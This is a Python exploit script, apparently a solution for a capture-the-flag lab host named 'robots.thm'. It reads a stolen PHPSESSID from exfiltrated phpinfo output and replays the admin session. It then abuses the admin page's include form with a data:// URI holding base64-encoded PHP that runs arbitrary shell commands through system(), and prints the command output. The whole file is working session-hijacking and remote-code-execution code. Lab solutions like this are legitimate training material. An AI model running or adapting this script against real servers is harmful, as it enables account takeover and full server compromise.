#!/usr/bin/env python3
"""Replay the admin session and use the lab's include form."""

import argparse
import base64
from pathlib import Path
import re

import requests

parser = argparse.ArgumentParser()
parser.add_argument("--ip", required=True, help="IP assigned to the current lab")
parser.add_argument("--exfil", type=Path, required=True, help="phpinfo HTML from the callback")
parser.add_argument("--php-file", type=Path)
parser.add_argument("command", nargs="?")
args = parser.parse_args()
html = args.exfil.read_text(encoding="utf-8", errors="replace")
matches = re.findall(r"PHPSESSID=([a-zA-Z0-9]+)", html)
if not matches:
    raise SystemExit("No PHPSESSID in exfiltrated phpinfo")
base = f"http://{args.ip}/harm/to/self"
session = requests.Session()
session.trust_env = False
session.headers.update({"Host": "robots.thm", "Cookie": f"PHPSESSID={matches[0]}"})
if not args.command and not args.php_file:
    response = session.get(f"{base}/admin.php", timeout=20)
    print("admin", response.status_code, "Test url" in response.text)
    raise SystemExit(0)
if args.php_file:
    php = args.php_file.read_text(encoding="utf-8")
else:
    command = base64.b64encode(f"echo ROBOT_BEGIN; {args.command}; echo ROBOT_END".encode()).decode()
    php = f"<?php system(base64_decode('{command}')); ?>"
encoded = base64.b64encode(php.encode()).decode()
response = session.post(
    f"{base}/admin.php",
    data={"url": f"data://text/plain;base64,{encoded}", "submit": "Submit"},
    timeout=30,
)
response.raise_for_status()
match = re.search(r"ROBOT_BEGIN\s*(.*?)\s*ROBOT_END", response.text, re.S)
print(match.group(1).strip() if match else response.text[-3000:])
